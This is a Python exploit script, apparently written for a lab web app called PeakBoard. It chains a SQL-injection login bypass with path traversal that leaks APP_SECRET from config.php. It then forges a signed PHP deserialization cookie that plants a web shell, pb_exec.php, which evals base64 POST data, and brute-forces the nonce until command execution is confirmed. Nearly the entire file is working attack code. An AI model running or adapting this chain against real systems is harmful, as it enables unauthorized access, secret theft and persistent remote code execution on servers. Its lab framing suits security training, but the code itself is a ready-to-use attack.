"""Establish a temporary PHP helper on the authorized SQ9 lab."""

import base64
import hashlib
import hmac
import re
import sys
import time
import zlib

import requests


base = "http://" + sys.argv[1]
session = requests.Session()
response = session.post(base + "/login.php", data={"username": "admin'-- -", "password": "x"}, timeout=8)
session_id = session.cookies.get("PHPSESSID")
if not session_id or not response.url.endswith("dashboard.php"):
    raise SystemExit("Could not obtain PeakBoard session")

# documents.php removes '../' once. The overlapping sequence '....//'
# becomes '../' afterwards, letting the download read config.php as text.
source = session.get(
    base + "/documents.php",
    params={"download": "....//includes/config.php"},
    timeout=8,
    allow_redirects=False,
)
match = re.search(
    r"define\(\s*['\"]APP_SECRET['\"]\s*,\s*['\"]([^'\"]+)['\"]",
    source.text,
)
if source.status_code != 200 or not source.text.startswith("<?php") or not match:
    raise SystemExit("Could not read APP_SECRET through documents.php")
base_key = match.group(1)
print("APP_SECRET recovered through documents.php", flush=True)


def php_string(value):
    return f's:{len(value.encode())}:"{value}";'


def make_cookie(nonce):
    helper = '<?php if(isset($_POST["c"])){ eval(base64_decode($_POST["c"])); } ?>'
    warmer = 'O:11:"CacheWarmer":2:{' + php_string("storePath") + php_string("/var/www/html") + php_string("entryKey") + php_string("pb_exec.php") + '}'
    processor = 'O:14:"BatchProcessor":2:{' + php_string("handler") + warmer + php_string("pending") + php_string(helper) + '}'
    payload = 'a:1:{' + php_string("preferences") + processor + '}'
    compressed = zlib.compress(payload.encode(), 6)
    digest = hmac.new((base_key + nonce).encode(), compressed, hashlib.sha256).hexdigest().encode()
    return base64.b64encode(digest + b"." + compressed).decode()


command = base64.b64encode(b'echo "SQ9_EXEC_OK";').decode()
for number in range(256):
    nonce = f"{number:02x}"
    headers = {"Cookie": "PHPSESSID=" + session_id + "; pb_prefs=" + make_cookie(nonce)}
    session.get(base + "/dashboard.php", headers=headers, timeout=8, allow_redirects=False)
    check = session.post(base + "/pb_exec.php", data={"c": command}, timeout=8, allow_redirects=False)
    if "SQ9_EXEC_OK" in check.text:
        print("nonce:", nonce, "helper:", "/pb_exec.php", flush=True)
        break
    time.sleep(0.1)
else:
    raise SystemExit("No nonce in expected range worked")
